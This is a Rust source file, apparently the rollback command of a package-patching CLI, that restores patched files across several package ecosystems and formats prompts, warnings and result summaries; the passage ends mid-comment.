use clap::Args;
use socket_patch_core::api::blob_fetcher::{
    fetch_blobs_by_hash, format_fetch_result, get_missing_before_blobs,
};
use socket_patch_core::crawlers::{CrawlerOptions, Ecosystem};
use socket_patch_core::manifest::cleanup_blobs::ArtifactReferences;
use socket_patch_core::manifest::operations::{manifest_exists, read_manifest, write_manifest};
use socket_patch_core::manifest::schema::{PatchFileInfo, PatchManifest, PatchRecord};
use socket_patch_core::patch::apply::{select_installed_variants, VariantSelector};
use socket_patch_core::patch::redirect::upstream::HostedPin;
use socket_patch_core::patch::rollback::{
    cannot_rollback_error, rollback_package_patch, verify_file_rollback, RollbackResult,
    VerifyRollbackResult, VerifyRollbackStatus,
};
use socket_patch_core::telemetry::{
    track_patch_rollback_failed, track_patch_rolled_back, RollbackRun, TelemetryAuth, MODE_AGENT,
};
use socket_patch_core::utils::purl::strip_purl_qualifiers;
use socket_patch_core::utils::purl_key::PurlKey;
use socket_patch_core::utils::target::{is_path_shaped, Target, TargetKind};
use socket_patch_core::vendor::{purl_keys_cover, RevertOpts, VendorState};
use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::time::Duration;

use crate::args::{apply_env_toggles, is_local_go, parse_bool_flag, GlobalArgs, RunApiClient};
use crate::commands::hosted_unwind::{run_hosted_leg_after, HostedLegOutcome, WRITE_FAILURE_KEY};
use crate::commands::lock_cli::acquire_or_emit;
use crate::commands::manifest_subset;
use crate::commands::superseded_record::superseded_by_hosted;
use crate::commands::vendored_backend::{
    KeepCause, RevertedEntry, VendorRevertStep, VendoredBackend,
};
use crate::ecosystem_dispatch::{
    distinct_npm_copies, find_all_packages_for_rollback, partition_purls,
    unsupported_ecosystem_report, unsupported_keys, JvmScope, UnsupportedKey,
};
use crate::json_envelope::{
    Command as EnvelopeCommand, Envelope, EnvelopeError, GcReport, PatchAction, PatchEvent,
    PatchEventFile, Status,
};
use crate::ui::{plural, StatusLine};

#[derive(Args)]
pub struct RollbackArgs {
    /// Package names, PURLs, UUIDs, or paths; omit to restore all patches.
    ///
    /// Paths and globs (e.g. `packages/foo`, `apps/**`) select patches whose
    /// installed copies live under matching paths. Multiple targets union.
    /// Omit to roll back ALL patch state — in-place patches, vendored
    /// patches, and hosted lockfile redirects.
    ///
    /// A token counts as a path only when it is path-shaped (contains a
    /// separator or a glob metacharacter, or is `./`-prefixed/absolute);
    /// anything else keeps the PURL/UUID identifier semantics, so a
    /// mistyped identifier stays a safe error rather than becoming a path
    /// scope. Path targets select installed copies — manifest entries with
    /// no installed package are reachable only by identifier or unscoped
    /// runs. Rollback restores EVERY installed copy of a selected patch:
    /// patches are tracked per-package, not per-path.
    pub targets: Vec<String>,

    #[command(flatten)]
    pub common: GlobalArgs,

    /// Keep local patch records and artifacts for later reuse.
    ///
    /// Restore the system (files and lockfiles) but preserve the local
    /// patch state for a later re-apply: manifest entries are kept,
    /// vendored artifacts and their ledger entries are kept (only the
    /// lockfile wiring is reverted), and no blob/archive cleanup runs.
    /// Hosted references have no local state to preserve.
    #[arg(
        long = "preserve-state",
        env = "SOCKET_PRESERVE_STATE",
        default_value_t = false,
        value_parser = parse_bool_flag,
    )]
    pub preserve_state: bool,
}

/// Join prompt clauses as an English list: `a`, `a and b`, `a, b, and c`.
pub(crate) fn join_clauses(clauses: &[String]) -> String {
    match clauses {
        [] => String::new(),
        [one] => one.clone(),
        [a, b] => format!("{a} and {b}"),
        [init @ .., last] => format!("{}, and {last}", init.join(", ")),
    }
}

/// The `hosted_state_not_preservable` run warning: a `--preserve-state`
/// run (rollback or remove) restored hosted pins to upstream anyway — the
/// lockfile pins are hosted mode's only record, so there is no local
/// state to keep.
pub(crate) fn hosted_state_not_preservable_warning() -> (String, String) {
    (
        "hosted_state_not_preservable".into(),
        "hosted wiring has no preservable local state: the lockfile pins are the only \
         record, and they now resolve upstream; re-run `scan --mode hosted` to re-wire"
            .into(),
    )
}

/// Capitalize the first character and end with `?`.
pub(crate) fn as_question(text: &str) -> String {
    if text.is_empty() {
        return String::new();
    }
    format!("{}?", crate::ui::sentence_case(text))
}

/// The default (destructive) rollback's confirmation prompt, naming only
/// the legs that have work.
fn rollback_prompt(manifest: usize, vendored: usize, hosted: usize, orphans: usize) -> String {
    let mut clauses: Vec<String> = Vec::new();
    if manifest > 0 {
        clauses.push(format!(
            "roll back {}",
            plural(manifest, "patch", "patches")
        ));
        clauses.push(format!(
            "remove {} from the local manifest",
            if manifest == 1 { "it" } else { "them" }
        ));
    }
    if vendored > 0 {
        // Vendored-mode entries live only in the ledger (their embedded
        // patch record is the local copy), so name the ledger records as
        // what goes, the way the manifest clause names its entries.
        clauses.push(format!(
            "delete {} and {} ledger {}",
            plural(vendored, "vendored artifact", "vendored artifacts"),
            if vendored == 1 { "its" } else { "their" },
            if vendored == 1 { "record" } else { "records" }
        ));
    }
    if hosted > 0 {
        clauses.push(format!(
            "restore {} to the upstream registry",
            plural(hosted, "hosted package", "hosted packages")
        ));
    }
    if orphans > 0 {
        clauses.push(format!(
            "delete {} with no ledger record",
            plural(orphans, "orphaned vendored dir", "orphaned vendored dirs")
        ));
    }
    as_question(&join_clauses(&clauses))
}

/// The PyPI `RECORD` warnings of `results` (`pypi_record_stale`: rows that
/// could not be put back, or that do not describe a restored file), each
/// with the manifest key of its package. They are the only sidecar
/// advisories `rollback` and `remove` report outside `sidecars[]`: no
/// other ecosystem's advisory is printed by either, whatever its severity
/// (an error-severity record is its package's failure and is reported with
/// it).
fn sidecar_warnings(
    results: &[RollbackResult],
) -> impl Iterator<Item = (&str, &socket_patch_core::patch::sidecars::SidecarAdvisory)> {
    use socket_patch_core::patch::sidecars::{SidecarAdvisoryCode, SidecarSeverity};
    results.iter().filter_map(|result| {
        let advisory = result.sidecar.as_ref()?.advisory.as_ref()?;
        (advisory.code == SidecarAdvisoryCode::PypiRecordStale
            && advisory.severity == SidecarSeverity::Warning)
            .then_some((result.package_key.as_str(), advisory))
    })
}

/// The human lines of the [`sidecar_warnings`] of `results`, without the
/// `Warning: ` label: one for each thing said, naming the packages it is
/// said of, as `apply` words them ([`crate::ui::sidecar_advisory_lines`]).
/// `rollback` and `remove` print these; under `--json` they are rollback's
/// `sidecars[]` and remove's `warnings[]` ([`sidecar_run_warnings`]).
pub(crate) fn sidecar_warning_lines(results: &[RollbackResult]) -> Vec<String> {
    crate::ui::sidecar_advisory_lines(sidecar_warnings(results))
        .into_iter()
        .map(|(_, line)| line)
        .collect()
}

/// The [`sidecar_warnings`] of `results` as run warnings, for an envelope
/// that has no `sidecars[]` (`remove`'s): one for each package, under the
/// advisory's own code (`pypi_record_stale`) and with the package named
/// in the detail as rollback's other per-package warnings name it
/// (`<purl>: <message>`). Two copies of a package that say the same are
/// one warning.
pub(crate) fn sidecar_run_warnings(results: &[RollbackResult]) -> Vec<(String, String)> {
    let mut warnings: Vec<(String, String)> = Vec::new();
    for (package_key, advisory) in sidecar_warnings(results) {
        // The code as `sidecars[]` spells it.
        let code = serde_json::to_value(advisory.code)
            .ok()
            .and_then(|code| code.as_str().map(str::to_string))
            .unwrap_or_default();
        let warning = (code, format!("{package_key}: {}", advisory.message));
        if !warnings.contains(&warning) {
            warnings.push(warning);
        }
    }
    warnings
}

/// `Error: Failed to roll back <purl>: <why>` — the per-package failure
/// line `--silent` runs print inline (their summary is muted).
pub(crate) fn format_rollback_failure(purl: &str, why: &str) -> String {
    format!("Error: Failed to roll back {purl}: {why}")
}

/// The closing stderr error of a human run whose stdout report lists
/// failed packages (under `--silent` the per-package
/// [`format_rollback_failure`] lines print instead).
fn format_rollback_failed(dry_run: bool) -> &'static str {
    if dry_run {
        "Error: Some patches cannot be rolled back."
    } else {
        "Error: Some patches could not be rolled back."
    }
}

/// Per-package counts, keyed by `package_key` so two physical copies of
/// one purl count once (apply's summary counts the same way). A package
/// with any failed copy counts as failed; otherwise it is "already
/// original" only when every copy is.
#[derive(Debug, Default, PartialEq, Eq)]
pub(crate) struct RollbackTally {
    /// Some copy had files restored (wet run).
    pub(crate) rolled_back: usize,
    /// Some copy is not yet original (dry run: would be rolled back).
    pub(crate) can_roll_back: usize,
    /// Every copy already matches its beforeHash.
    pub(crate) already: usize,
    /// Some copy failed.
    pub(crate) failed: usize,
}

pub(crate) fn tally_rollback_results(results: &[RollbackResult]) -> RollbackTally {
    let mut by_key: std::collections::BTreeMap<&str, Vec<&RollbackResult>> =
        std::collections::BTreeMap::new();
    for r in results {
        by_key.entry(r.package_key.as_str()).or_default().push(r);
    }
    let mut tally = RollbackTally::default();
    for copies in by_key.values() {
        if copies.iter().any(|r| !r.success) {
            tally.failed += 1;
            continue;
        }
        if copies.iter().all(|r| all_files_already_original(r)) {
            tally.already += 1;
            continue;
        }
        tally.can_roll_back += 1;
        if copies.iter().any(|r| !r.files_rolled_back.is_empty()) {
            tally.rolled_back += 1;
        }
    }
    tally
}

/// The dry-run verification block, followed by the reason for each
/// package that cannot be rolled back (a dry run prints no other
/// failure report).
fn format_rollback_dry_run_counts(results: &[RollbackResult], cwd: &Path) -> Vec<String> {
    let tally = tally_rollback_results(results);
    let mut lines = vec![
        String::new(),
        "Rollback verification complete:".to_string(),
        format!(
            "  {} can be rolled back",
            plural(tally.can_roll_back, "package", "packages")
        ),
    ];
    if tally.already > 0 {
        lines.push(format!(
            "  {} already in original state",
            plural(tally.already, "package", "packages")
        ));
    }
    if tally.failed > 0 {
        lines.push(format!(
            "  {} cannot be rolled back",
            plural(tally.failed, "package", "packages")
        ));
    }
    lines.extend(format_rollback_failures(results, cwd));
    lines
}

/// `  <purl> (<copy>)` — the copy path only when the package has several.
fn copy_label(
    results: &[RollbackResult],
    r: &RollbackResult,
    note: Option<&str>,
    cwd: &Path,
) -> String {
    let copies = results
        .iter()
        .filter(|o| o.package_key == r.package_key)
        .count();
    let copy = (copies > 1).then(|| crate::ui::display_copy_path(&r.package_path, cwd));
    match (copy, note) {
        (Some(c), Some(n)) => format!("  {} ({c}, {n})", r.package_key),
        (Some(c), None) => format!("  {} ({c})", r.package_key),
        (None, Some(n)) => format!("  {} ({n})", r.package_key),
        (None, None) => format!("  {}", r.package_key),
    }
}

/// The `Failed to roll back:` section (empty when nothing failed).
fn format_rollback_failures(results: &[RollbackResult], cwd: &Path) -> Vec<String> {
    let failed: Vec<String> = results
        .iter()
        .filter(|r| !r.success)
        .map(|r| {
            format!(
                "{}: {}",
                copy_label(results, r, None, cwd),
                r.error.as_deref().unwrap_or("unknown error")
            )
        })
        .collect();
    let mut lines = Vec::new();
    if !failed.is_empty() {
        lines.push(String::new());
        lines.push("Failed to roll back:".to_string());
        lines.extend(failed);
    }
    lines.extend(format_neither_content_remedy(results));
    lines
}

/// The ways out of a failed copy with a file that holds neither side of
/// its patch (`HashMismatch`): a rollback fails on it on every run, and
/// nothing socket-patch has can restore it. Reinstalling the package puts
/// an edited copy's published files back (a gem names its own command:
/// `bundle install` keeps an installed gem as it is), after which the
/// rollback goes through; `remove --skip-rollback` drops the record
/// instead, which is the way out for another build of the package. Empty
/// when no failed copy has such a file.
fn format_neither_content_remedy(results: &[RollbackResult]) -> Vec<String> {
    let reinstall: std::collections::BTreeSet<String> = results
        .iter()
        .filter(|r| {
            !r.success
                && r.files_verified
                    .iter()
                    .any(|f| f.status == VerifyRollbackStatus::HashMismatch)
        })
        .map(|r| crate::ui::reinstall_remedy(&r.package_key))
        .collect();
    if reinstall.is_empty() {
        return Vec::new();
    }
    let mut lines = vec![
        String::new(),
        "A file that holds neither content was edited, or is another build's; nothing here \
         can restore it:"
            .to_string(),
    ];
    lines.extend(reinstall.iter().map(|remedy| {
        format!("  {remedy} to get the published files back, then roll back again.")
    }));
    lines.push(
        "  Or drop the record and leave the files as they are: \
         `socket-patch remove <purl> --skip-rollback`."
            .to_string(),
    );
    lines
}

/// Purls (qualifiers stripped) whose installed tree this run leaves
/// original: restored now, restorable on a dry run, or already original.
/// Any successful in-place result that verified files qualifies — so a
/// dry run's reinstall note matches the wet run's, and a never-patched
/// tree is not reported as still holding patched bytes.
fn handled_in_place(results: &[RollbackResult]) -> HashSet<&str> {
    results
        .iter()
        .filter(|r| r.success && (!r.files_rolled_back.is_empty() || !r.files_verified.is_empty()))
        .map(|r| strip_purl_qualifiers(&r.package_key))
        .collect()
}

/// The manifest records no scope (#450), so this run's view of a record
/// says nothing about the copy the patch may also have been applied to in
/// the other scope: a project apply rolled back with `-g` (or a `-g` apply
/// rolled back from the project) finds an untouched copy, or none, here
/// while the patched one sits in the other scope. Of `purls` (the records
/// about to leave the manifest), those with a copy in the other scope (the
/// project at `--cwd` for a global run, the default global install
/// otherwise) whose files still hold the patch's afterHash content, with
/// that copy's path. Their records must stay.
async fn patched_in_other_scope(
    purls: &[String],
    manifest: &PatchManifest,
    common: &GlobalArgs,
    socket_dir: &Path,
    this_scope: &HashSet<&str>,
) -> Vec<(String, PathBuf)> {
    if purls.is_empty() {
        return Vec::new();
    }
    let partitioned = partition_purls(purls, common.ecosystems.as_deref());
    let other = CrawlerOptions {
        global: !common.is_global(),
        global_prefix: None,
        ..common.crawler_options()
    };
    let found = find_all_packages_for_rollback(&partitioned, &other, true).await;
    let blobs = socket_dir.join("blobs");
    let mut patched = Vec::new();
    for purl in purls {
        let (Some(record), Some(paths)) = (manifest.patches.get(purl), found.get(purl)) else {
            continue;
        };
        for path in paths {
            // Both scopes can resolve to one tree (a `--cwd` inside the
            // global root): this run already verified that copy.
            if this_scope.contains(path.to_string_lossy().as_ref()) {
                continue;
            }
            if copy_holds_patch(path, record, &blobs).await {
                patched.push((purl.clone(), path.clone()));
                break;
            }
        }
    }
    patched
}

/// Whether some file of `record` in the copy at `path` still holds the
/// patch's afterHash content, or cannot be read to tell.
async fn copy_holds_patch(path: &Path, record: &PatchRecord, blobs: &Path) -> bool {
    for (file, info) in &record.files {
        let v = verify_file_rollback(path, file, info, blobs).await;
        // A file that is there but cannot be hashed may still hold
        // the patched bytes: keep the record rather than strand it.
        let unverifiable = v.current_hash.is_none()
            && v.status != VerifyRollbackStatus::AlreadyOriginal
            && !v.is_absent();
        // `Ready` also covers npm's LF-shebang form of a patched
        // bin, whose hash is not the afterHash.
        if unverifiable
            || v.status == VerifyRollbackStatus::Ready
            || v.current_hash.as_deref() == Some(info.after_hash.as_str())
        {
            return true;
        }
    }
    false
}

/// Drop from `copies` the gem copies this run has nothing to restore in:
/// a copy Bundler never loads for the project (another project's, in a
/// `gem env` home) that holds nothing of the patch. `apply` does not write
/// such a copy (#2313), so its content, as published or not, is neither
/// this project's to restore nor a failure of the rollback. A copy that
/// holds the patch stays, under every record of its release: an earlier
/// release patched it there, and the variant narrowing has to see it.
async fn drop_untouched_unloaded_gem_copies(
    copies: &mut HashMap<String, Vec<PathBuf>>,
    manifest: &PatchManifest,
    options: &CrawlerOptions,
    blobs: &Path,
) {
    let is_gem = |purl: &str| Ecosystem::from_purl(purl) == Some(Ecosystem::Gem);
    let mut loaded: HashMap<String, Vec<PathBuf>> = copies
        .iter()
        .filter(|(purl, _)| is_gem(purl))
        .map(|(purl, paths)| (purl.clone(), paths.clone()))
        .collect();
    if loaded.is_empty() {
        return;
    }
    crate::ecosystem_dispatch::retain_bundler_loaded_gem_copies(&mut loaded, options).await;
    let is_loaded = |purl: &str, path: &PathBuf| loaded.get(purl).is_some_and(|l| l.contains(path));
    // (base purl, copy) of the unloaded copies that hold the patch.
    let mut patched: HashSet<(String, PathBuf)> = HashSet::new();
    for (purl, paths) in copies.iter().filter(|(purl, _)| is_gem(purl)) {
        let Some(record) = manifest.patches.get(purl) else {
            continue;
        };
        for path in paths.iter().filter(|path| !is_loaded(purl, path)) {
            let key = (strip_purl_qualifiers(purl).to_string(), path.clone());
            if !patched.contains(&key) && copy_holds_patch(path, record, blobs).await {
                patched.insert(key);
            }
        }
    }
    for (purl, paths) in copies.iter_mut().filter(|(purl, _)| is_gem(purl)) {
        let base = strip_purl_qualifiers(purl).to_string();
        paths.retain(|path| {
            is_loaded(purl, path) || patched.contains(&(base.clone(), path.clone()))
        });
    }
    copies.retain(|_, paths| !paths.is_empty());
}

/// `rollback`'s pointer at the scope that still holds a patched copy: a
/// rollback of just that purl, naming `--cwd` when the run used one (the record lives in that
/// project's manifest). The command names the release without the record's
/// qualifiers (`?platform=ruby`, `?artifact_id=...`): the record was kept
/// with its whole variant group, a base purl selects that group, and a `?`
/// is a glob character to the shell. The purl and the directory are quoted
/// where a shell would otherwise read them as more than one word.
fn patched_in_other_scope_warning(purl: &str, path: &Path, common: &GlobalArgs) -> String {
    let word = crate::ui::shell_word(strip_purl_qualifiers(purl));
    let (scope, mut command) = if common.is_global() {
        ("the project", format!("socket-patch rollback {word}"))
    } else {
        (
            "the global install",
            format!("socket-patch rollback {word} -g"),
        )
    };
    if common.cwd != Path::new(".") {
        command.push_str(&format!(
            " --cwd {}",
            crate::ui::shell_word(&common.cwd.to_string_lossy())
        ));
    }
    format!(
        "{purl}: its copy in {scope} ({}) is still patched or could not be \
         verified, so its manifest record was kept; run `{command}` to restore it",
        path.display()
    )
}

/// The wet run's per-package blocks: what was rolled back (naming each
/// physical copy when a package has several) and what failed. The rolled
/// back packages are counted in their heading and listed by purl; `style`
/// opens each of their lines with a check mark where the terminal shows
/// one.
fn format_rollback_results(
    results: &[RollbackResult],
    cwd: &Path,
    style: crate::ui::Style,
) -> Vec<String> {
    let mut rolled_back: Vec<String> = results
        .iter()
        .filter(|r| r.success && !r.files_rolled_back.is_empty())
        .map(|r| copy_label(results, r, None, cwd))
        .chain(
            results
                .iter()
                .filter(|r| r.success && all_files_already_original(r))
                .map(|r| copy_label(results, r, Some("already original"), cwd)),
        )
        .collect();
    rolled_back.sort();
    let mut lines = Vec::new();
    if !rolled_back.is_empty() {
        let packages: std::collections::BTreeSet<&str> = results
            .iter()
            .filter(|r| {
                r.success && (!r.files_rolled_back.is_empty() || all_files_already_original(r))
            })
            .map(|r| r.package_key.as_str())
            .collect();
        lines.push(String::new());
        lines.push(format!(
            "Rolled back {}:",
            plural(packages.len(), "package", "packages")
        ));
        // A label opens with two spaces: the mark takes the first.
        lines.extend(
            rolled_back
                .iter()
                .map(|label| format!("{}{}", style.check(), &label[1..])),
        );
    }
    lines.extend(format_rollback_failures(results, cwd));
    lines
}

/// Whether the wet run's `Rolled back N packages:` block
/// ([`format_rollback_results`]) already names every purl of `removed`:
/// the manifest removal is then one line, not the same list again.
fn removal_already_listed(results: &[RollbackResult], removed: &[String]) -> bool {
    removed.iter().all(|purl| {
        results.iter().any(|r| {
            r.success
                && r.package_key == *purl
                && (!r.files_rolled_back.is_empty() || all_files_already_original(r))
        })
    })
}

/// `--preserve-state`'s closing line (names vendored artifacts only when
/// some were preserved). Shared with `remove --preserve-state`.
pub(crate) fn format_preserved_note(entries: usize, vendored: usize) -> String {
    let entries_part = if entries == 1 {
        "Manifest entry"
    } else {
        "Manifest entries"
    };
    let (what, reapply) = match vendored {
        0 => (entries_part.to_string(), "`socket-patch apply`"),
        1 => (
            format!("{entries_part} and vendored artifact"),
            "`socket-patch apply` or `socket-patch vendor`",
        ),
        _ => (
            format!("{entries_part} and vendored artifacts"),
            "`socket-patch apply` or `socket-patch vendor`",
        ),
    };
    format!("{what} preserved (--preserve-state); re-apply with {reapply}.")
}

/// The GC line: `Freed 328.28 KB of unused blobs and archives`.
fn format_gc_freed(bytes: u64, dry_run: bool) -> String {
    format!(
        "{} {} of unused blobs and archives",
        if dry_run { "Would free" } else { "Freed" },
        socket_patch_core::manifest::cleanup_blobs::format_bytes(bytes)
    )
}

/// Appended to the generic stale-install advisory when a Bun advisory
/// fired in the same run: Bun's hoisted linker keeps the patched copy
/// through a plain `bun install` (#764), so "the next package-manager
/// install" alone would contradict it.
const BUN_REINSTALL_QUALIFIER: &str =
    " (Bun: a plain `bun install` keeps them; run `bun install --force`)";

/// True when the run's leg warnings carry a Bun reinstall advisory.
fn bun_reinstall_advised<'a>(mut codes: impl Iterator<Item = &'a str>) -> bool {
    codes.any(|c| {
        c == socket_patch_core::vendor::bun_lock::REINSTALL_REQUIRED
            || c == "redirect_bun_reinstall_required"
    })
}

/// Appended to the generic reinstall note next to a gem the unwind left on
/// its patched build (#2086): Bundler counts an installed gem as satisfied.
const GEM_REINSTALL_QUALIFIER: &str =
    " (Bundler: `bundle install` keeps an installed gem; see the gem warning for what to run)";

/// True when the run's leg warnings name a gem still on its patched build.
fn gem_reinstall_advised<'a>(mut codes: impl Iterator<Item = &'a str>) -> bool {
    codes.any(|c| c == crate::commands::gem_refresh::Direction::Upstream.stale_code())
}

/// The package managers whose reinstall advisory qualifies the generic
/// reinstall note: Bun (#764), PyPI (#477) and Bundler (#2086).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct ReinstallAdvised {
    bun: bool,
    pypi: bool,
    gem: bool,
}

impl ReinstallAdvised {
    fn of<'a>(codes: impl Iterator<Item = &'a str> + Clone) -> Self {
        Self {
            bun: bun_reinstall_advised(codes.clone()),
            pypi: crate::commands::pypi_reinstall::advised(codes.clone()),
            gem: gem_reinstall_advised(codes),
        }
    }
}

/// The qualifiers the generic reinstall note gets next to those advisories.
fn reinstall_qualifiers(advised: ReinstallAdvised) -> String {
    format!(
        "{}{}{}",
        if advised.bun {
            BUN_REINSTALL_QUALIFIER
        } else {
            ""
        },
        if advised.pypi {
            crate::commands::pypi_reinstall::NOTE_QUALIFIER
        } else {
            ""
        },
        if advised.gem {
            GEM_REINSTALL_QUALIFIER
        } else {
            ""
        }
    )
}

/// The reinstall note for packages whose wiring was undone but whose
/// installed tree still holds patched bytes.
fn format_reinstall_note(still_patched: usize, dry_run: bool, advised: ReinstallAdvised) -> String {
    let keep = match (still_patched == 1, dry_run) {
        (true, false) => "keeps its",
        (true, true) => "would keep its",
        (false, false) => "keep their",
        (false, true) => "would keep their",
    };
    format!(
        "Note: {} {keep} patched bytes in installed trees until the next \
         package-manager install{}.",
        plural(still_patched, "unwired package", "unwired packages"),
        reinstall_qualifiers(advised)
    )
}

/// One classified rollback target token.
#[derive(Debug, Clone, PartialEq)]
pub(crate) enum RollbackTarget {
    /// A UUID, purl or package name in the shared target grammar
    /// ([`Target::matches_patch`]).
    Identifier(Target),
    /// A path glob scoping the run to patches with an installed copy
    /// under a matching path.
    PathGlob(String),
}

/// Shape-classify a target token. Only path-SHAPED tokens become globs
/// ([`is_path_shaped`]: separator, glob metachar, `./` prefix, or absolute;
/// an npm `@scope/name` is a name); `pkg:` and every other token keep the
/// shared target grammar, so a truncated UUID or a mistyped name stays a
/// safe "No patch found matching identifier" error instead of silently
/// selecting a directory subtree.
///
/// A path-shaped token without glob metacharacters (composer
/// `vendor/pkg`, a go module path) is promoted back to a name once the
/// stores are loaded, when it selects a recorded or hosted patch.
pub(crate) fn classify_target(token: &str) -> RollbackTarget {
    if is_path_shaped(token) {
        RollbackTarget::PathGlob(token.to_string())
    } else {
        RollbackTarget::Identifier(Target::parse(token))
    }
}

/// A path-shaped token that could also be a slash-containing package
/// name: relative, no glob metacharacter or backslash, no `.` / `..`
/// segment (`./x` and `x/..` are always paths).
fn is_name_shaped_path(token: &str) -> bool {
    !token.contains(['*', '?', '[', '\\'])
        && !std::path::Path::new(token).is_absolute()
        && !token.starts_with('/')
        && token
            .split('/')
            .all(|seg| !seg.is_empty() && seg != "." && seg != "..")
}

/// Everything one rollback pass learned.
///
/// `success` means "no attempted rollback failed" — per-package semantics
/// only. Entries whose package is not installed are NOT failures and never
/// flip it: apply and rollback are deliberately asymmetric here. Apply's job
/// is "make the tree patched", so an unmatched purl means the job was NOT
/// done (apply's all-unmatched run exits 1 / `partialFailure`); rollback's
/// job is "make the tree unpatched", and a not-installed package already
/// satisfies that end state — so even a run whose in-scope targets ALL turn
/// out not-installed exits 0 / `success`. Do not "fix" this into symmetry:
/// `remove` also rides on it (it drops long-uninstalled entries from the
/// manifest via `RollbackOutcome::not_installed`).
pub(crate) struct RollbackOutcome {
    /// No attempted rollback failed (per-package; see above).
    pub(crate) success: bool,
    pub(crate) results: Vec<RollbackResult>,
    /// Vendor-owned purls excluded from in-place rollback (benign).
    pub(crate) vendored_skipped: Vec<String>,
    /// In-scope manifest entries with no installed package on disk —
    /// apply's `unmatched` twin (`package_not_installed`). Never in the
    /// before-blob plan, never a failed result. Sorted for determinism.
    pub(crate) not_installed: Vec<String>,
    /// Release-variant manifest entries narrowed away by
    /// `select_installed_variants` (their distribution is not on disk;
    /// an attempted sibling covered the group). The manifest-cleanup
    /// default drops them with their group. Empty on early returns.
    pub(crate) narrowed_out: Vec<String>,
    /// The run aborted at the before-blob gate BEFORE any restore ran
    /// (offline with missing blobs, or a failed download). The CLI
    /// boundary's manifest-cleanup default must skip entirely: nothing
    /// was restored, so nothing is removable and the GC must not sweep
    /// the revert data the retry needs.
    pub(crate) aborted: bool,
    /// Run warnings `(code, detail)` for copies left alone without failing
    /// the run (`gradle_m2_copy_not_restored`, `rollback_record_superseded`).
    pub(crate) warnings: Vec<(String, String)>,
    /// In-scope manifest entries superseded by a live hosted pin whose
    /// installed copies hold neither side of the recorded patch (#933):
    /// left to the hosted leg's lock restore instead of failing, and
    /// removable from the manifest like a rolled-back entry. Sorted.
    pub(crate) superseded: Vec<String>,
}

/// How `rollback_patches_inner` selects manifest entries.
pub(crate) enum InnerSelection<'a> {
    /// The legacy single-identifier filter (`remove`'s delegation): a
    /// no-match identifier is an error, a missing manifest is an error,
    /// and `None` selects the whole manifest.
    Identifier(Option<&'a Target>),
    /// A pre-resolved purl set from the CLI boundary's target resolver
    /// (identifiers ∪ path globs ∪ everything). No-match and
    /// missing-manifest handling already happened upstream, so an empty
    /// selection is a quiet success; `announce_empty` keeps the "No
    /// patches found in manifest" line for an unscoped run with no work
    /// in ANY leg (a hosted-/vendored-only project has work, so it is
    /// not "no patches").
    ///
    /// `replacing` is set by an agent-mode `scan` / `get` that rolls a
    /// recorded patch back because another patch replaces it
    /// (`roll_back_replaced_patches`): the apply of the new patch follows
    /// in the same run, so what this rollback says about build output is
    /// worded for a replacement, not for a package left unpatched.
    Scope {
        purls: &'a HashSet<String>,
        announce_empty: bool,
        replacing: bool,
    },
}

// ── local-redirect rollback helpers (go only) ────────────────────────────────
// Local go rolls back by dropping the project-local redirect (go's `replace`
// directive) + the patched copy — no in-place restore, no before-blob. Cargo
// patches in place (vendored or registry cache), so it rolls back in place from
// before-blobs like npm/pypi. `is_local_go` is shared with `apply`, which
// creates the same redirects.

/// The before-blob gate's manifest: the ATTEMPTED (crawler-discovered)
/// entries of `scoped`, minus local-redirect PURLs (local-mode go). Those
/// roll back by dropping a project-local redirect and read no blobs, so a
/// missing before-blob must not block (or trigger a needless download for)
/// an offline redirect rollback.
fn before_blob_gate_manifest<'a>(
    scoped: &'a PatchManifest,
    attempted: &HashSet<&str>,
    common: &GlobalArgs,
) -> Cow<'a, PatchManifest> {
    manifest_subset(scoped, |purl, _| {
        attempted.contains(purl) && !is_local_go(purl, common)
    })
}

/// Roll back a local-go redirect (drop the `go.mod` `replace` directive + the
/// patched copy under `.socket/go-patches/`), or `None` if `purl` isn't a
/// local-go target (caller falls back to in-place rollback). The module cache
/// is left pristine by the redirect, so there is no before-blob to restore;
/// mirrors apply's `try_local_go_apply`. Go has no `vendor/` fallthrough (apply
/// always redirects local go), so there is no vendored discriminator here.
async fn try_rollback_local_go(
    purl: &str,
    pkg_path: &Path,
    patch: &PatchRecord,
    common: &GlobalArgs,
) -> Option<RollbackResult> {
    use socket_patch_core::patch::redirect::golang_local::remove_go_redirect;
    use socket_patch_core::vendor::go_mod_edit::{ReplaceOwner, GO_PATCHES_DIR};
    if !is_local_go(purl, common) {
        return None;
    }
    let mut result = RollbackResult {
        package_key: purl.to_string(),
        package_path: pkg_path.display().to_string(),
        success: true,
        files_verified: Vec::new(),
        // The engine leaves `files_rolled_back` empty on dry-run (verify
        // only); match it so the JSON `rolledBack` count never claims a dry
        // run mutated anything.
        files_rolled_back: if common.dry_run {
            Vec::new()
        } else {
            patch.files.keys().cloned().collect()
        },
        error: None,
        // The go redirect leaves the module cache pristine — no in-place
        // bytes changed, so there is no sidecar state to resync.
        sidecar: None,
    };
    if let Err(e) = remove_go_redirect(
        purl,
        &common.cwd,
        GO_PATCHES_DIR,
        ReplaceOwner::GoPatches,
        common.dry_run,
    )
    .await
    {
        result.success = false;
        result.files_rolled_back.clear();
        result.error = Some(e.to_string());
    }
    Some(result)
}

fn find_patches_to_rollback(manifest: &PatchManifest, target: Option<&Target>) -> Vec<String> {
    manifest
        .patches
        .iter()
        .filter(|(purl, patch)| target.is_none_or(|t| t.matches_patch(purl, &patch.uuid)))
        .map(|(purl, _)| purl.clone())
        .collect()
}

fn verify_rollback_status_str(status: &VerifyRollbackStatus) -> &'static str {
    match status {
        VerifyRollbackStatus::Ready => "ready",
        VerifyRollbackStatus::AlreadyOriginal => "already_original",
        VerifyRollbackStatus::HashMismatch => "hash_mismatch",
        VerifyRollbackStatus::NotFound => "not_found",
        VerifyRollbackStatus::MissingBlob => "missing_blob",
    }
}

/// True when every file the engine verified for this package is already
/// at its original (`beforeHash`) state — i.e. the rollback is a complete
/// no-op on disk.
///
/// This is the rollback-side mirror of apply's `all_files_already_patched`.
/// The `!is_empty()` guard is essential: `Iterator::all` over an empty
/// slice is vacuously `true`. Without it a result with no verified files
/// — a zero-file patch record, or a result whose `files_verified` came
/// back empty — would be mislabeled "already original" and miscounted as
/// a no-op even though nothing matched `beforeHash`.
pub(crate) fn all_files_already_original(result: &RollbackResult) -> bool {
    !result.files_verified.is_empty()
        && result
            .files_verified
            .iter()
            .all(|f| f.status == VerifyRollbackStatus::AlreadyOriginal)
}

/// The camelCase per-file status a failed event's `details.filesVerified`
